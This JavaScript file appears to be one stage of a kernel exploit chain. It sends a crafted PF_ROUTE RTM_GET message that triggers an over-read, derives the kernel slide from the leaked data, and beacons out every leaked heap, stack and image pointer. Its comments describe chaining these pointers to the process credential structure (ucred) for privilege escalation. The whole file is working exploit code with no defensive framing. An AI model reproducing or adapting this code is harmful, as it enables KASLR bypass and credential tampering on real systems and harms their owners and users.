// F12 heap-pointer harvest: re-dump the RTM_GET over-read window with NO image-range filter.
// dce_f12rva.js only beaconed qwords >= 0xffffffff80000000 (image), discarding kernel HEAP/STACK
// pointers (socket, curthread/td, proc, pcb, ucred) which live BELOW that (0xfffffe.. / 0xffff8..).
// Any such pointer chains to ucred (td+8=td_proc, td_proc+0x40=p_ucred, so+0x..=so_cred) and lets
// the F7 copy-gadget bootstrap-read to the cred. The route_output frame is a kernel STACK frame, so
// it very likely holds curthread and the PF_ROUTE socket pointer.
//
// poc_run = proven Finding-12 RTM_GET leak (batch). poc_main = pure stage reads (works post-pivot):
// dump EVERY non-zero canonical qword with a range class. Beacons: HEAP.
//   IMG  = 0xffffffff80000000..0xffffffff84ffffff  (text/data+slide; unslid shown)
//   DMAP = 0xffffd8.. / 0xffffe8..                 (direct map)
//   HEAP = other canonical kernel (0xffff8000.. +)  <== td/proc/socket candidates
// Offline: a HEAP qword repeated across boots at a stable frame offset = a real struct pointer.

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

const AF_ROUTE = 17;
const SOCK_RAW = 3;
const RTM_VERSION = 5;
const RTM_GET = 4;
const RTA_DST = 0x1;
const RTA_GENMASK = 0x8;
const RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98;
const RTM_SEQ_MAGIC = 0x13371337;
const MSG_DONTWAIT = 0x80;
const SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4;
const SYS_RECVFROM = 0x1d;
const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const SYS_NANOSLEEP = 0xf0;

const GUARD_UNSLID = 0xffffffff83b5c310n;
const TEXT_BASE_UNSLID = 0xffffffff80210000n;
const SLIDE = 0x14680000n; // this boot (re-derived + checked below)

let leak_state = null;

function build_rtm_get() {
  const dst_off = RTM_HDR;
  const genmask_off = dst_off + 0x10;
  const author_off = genmask_off + 0x100;
  const author_len = 0xff;
  const msglen = author_off + 0x100;

  const msg = malloc(msglen);
  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION);
  write8(msg + 0x03, RTM_GET);
  write16(msg + 0x04, 0);
  write32(msg + 0x08, 0);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR);
  write32(msg + 0x14, RTM_SEQ_MAGIC);
  write8(msg + dst_off + 0x00, 0x10);
  write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f);
  write8(msg + genmask_off + 0x00, 0xff);
  write8(msg + author_off + 0x00, author_len);
  write8(msg + author_off + 0x01, AF_INET6);
  return { msg, msglen };
}

function poc_run() {
  const backing = native_context.stage.backing;
  const { msg, msglen } = build_rtm_get();
  const reply_cap = 0x800;
  const reply = malloc(reply_cap);
  const one = malloc(4);
  write32(one, 1);
  const ts = malloc(0x10);
  write64(ts + 0, 0);
  write64(ts + 8, 10000000);

  leak_state = { backing, reply_off: reply - backing, reply_cap, msglen };

  const sock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  sock.socket = true;
  const opt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  opt.fd = true;
  const wr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  wr.fd = true;
  const nap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd = poc_syscall(SYS_RECVFROM, [0, reply, reply_cap, MSG_DONTWAIT, 0, 0]);
  rd.fd = true;
  return [sock, opt, wr, nap, rd];
}

function cls(V) {
  if (V >= 0xffffffff80000000n && V <= 0xffffffff84ffffffn) return 'IMG';
  if ((V >> 40n) === 0xffffd8n || (V >> 40n) === 0xffffe8n || (V >> 40n) === 0xffffd9n) return 'DMAP';
  // canonical kernel half, not image, not dmap => heap/stack
  if (V >= 0xffff800000000000n) return 'HEAP';
  return 'other';
}

function poc_main() {
  if (!leak_state) { beacon('HEAP', 'leak_state missing'); flush_beacons(); return; }
  const s = leak_state;
  const len = s.reply_cap;
  const bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) bytes[i] = stage_view.getUint8(s.reply_off + i);

  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) {
    if (bytes[i] === 0xff && bytes[i + 1] === 0x1c) { author = i; break; }
  }
  if (author < 0) { beacon('HEAP', 'AUTHOR not found; retry'); flush_beacons(); return; }

  const readq = (o) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(bytes[o + k] | 0); return v; };

  // confirm slide/base from the guard anchor
  const r15 = readq(author + 0xa8);
  const slide = r15 - GUARD_UNSLID;
  beacon('HEAP', `KBASE slide=0x${slide.toString(16)} base=0x${(TEXT_BASE_UNSLID + slide).toString(16)} aligned=${(slide & 0xffffn) === 0n ? 1 : 0}`);
  flush_beacons();

  // dump EVERY non-zero canonical qword (whole reply), classified. HEAP ones are the prize.
  let nHeap = 0, nImg = 0, nDmap = 0;
  for (let o = 0; o + 8 <= len; o += 8) {
    const V = readq(o);
    if (V === 0n) continue;
    const c = cls(V);
    if (c === 'other') continue;
    const reg = (o >= author && o < author + 0x100) ? 'A' : 'r';
    if (c === 'HEAP') {
      nHeap++;
      beacon('HEAP', `@0x${o.toString(16)}(${reg}) HEAP=0x${V.toString(16)}`);
    } else if (c === 'IMG') {
      nImg++;
      beacon('HEAP', `@0x${o.toString(16)}(${reg}) IMG=0x${V.toString(16)} unslid=0x${(V - slide).toString(16)}`);
    } else { nDmap++; }
    if ((o & 0x3f) === 0x38) flush_beacons();
  }
  flush_beacons();
  beacon('HEAP', `DONE heap=${nHeap} img=${nImg} dmap=${nDmap}. HEAP qwords = td/proc/socket/pcb candidates to chain to ucred via F7 copy-gadget read.`);
  flush_beacons();
}
